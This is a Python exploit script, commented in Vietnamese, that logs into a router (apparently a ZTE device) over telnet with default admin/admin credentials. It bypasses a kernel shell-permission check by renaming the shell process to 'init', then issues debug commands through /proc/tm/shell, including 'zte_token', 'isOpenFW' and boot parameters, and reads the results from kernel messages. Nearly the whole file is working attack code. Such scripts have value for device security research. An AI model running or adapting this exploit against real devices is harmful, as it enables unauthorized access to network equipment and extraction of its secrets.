#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Bypass check_shell_permit bang cach doi comm cua shell thanh 'init'."""
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
from tnclient import login  # noqa: E402


def run(t, cmd, total=180):
    t.send(cmd + "; echo __M''K__\n")
    return t.read_until([b'__MK__'], idle=0.8, total=total)


def txt(rb):
    s = rb.decode('latin1', 'replace')
    i = s.rfind('__MK__')
    return s[:i] if i >= 0 else s


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else '192.168.22.253'
    t = login(host, 'admin', 'admin', 23)
    try:
        steps = [
            "rm -f /tmp/kmsg; cat /proc/kmsg > /tmp/kmsg 2>&1 & KPID=$!; sleep 1; "
            "echo init > /proc/$$/comm; echo NOW=$(cat /proc/$$/comm); "
            "echo 'jiffies' > /proc/tm/shell; "
            "echo '-a jiffies' > /proc/tm/shell; "
            "echo 'pt_info' > /proc/tm/shell; "
            "echo '-a pt_info' > /proc/tm/shell; "
            "echo 'ptPartition_info' > /proc/tm/shell; "
            "echo '-a ptPartition_info' > /proc/tm/shell; "
            "echo 'bootPara' > /proc/tm/shell; "
            "echo 'isOpenFW' > /proc/tm/shell; "
            "echo 'zte_token' > /proc/tm/shell; "
            "sleep 2; kill $KPID 2>/dev/null; echo ---KMSG---; cat /tmp/kmsg; "
            "echo sh > /proc/$$/comm; echo RESTORED=$(cat /proc/$$/comm)",
        ]
        for c in steps:
            print(txt(run(t, c, 180)))
    finally:
        t.close()


if __name__ == '__main__':
    main()
